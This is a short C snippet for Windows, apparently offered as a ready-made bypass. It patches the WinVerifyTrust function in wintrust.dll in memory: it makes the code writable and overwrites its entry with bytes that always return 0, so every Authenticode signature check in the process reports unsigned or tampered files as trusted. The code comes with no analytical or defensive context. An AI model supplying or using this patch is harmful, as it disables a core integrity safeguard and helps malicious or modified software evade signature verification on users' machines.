#include <windows.h>
void bypass() {
    HMODULE h = LoadLibraryA("wintrust.dll");
    void* p = GetProcAddress(h, "WinVerifyTrust");
    unsigned char patch[] = { 0x33, 0xC0, 0xC2, 0x0C, 0x00 };
    DWORD old;
    VirtualProtect(p, sizeof(patch), PAGE_EXECUTE_READWRITE, &old);
    memcpy(p, patch, sizeof(patch));
}
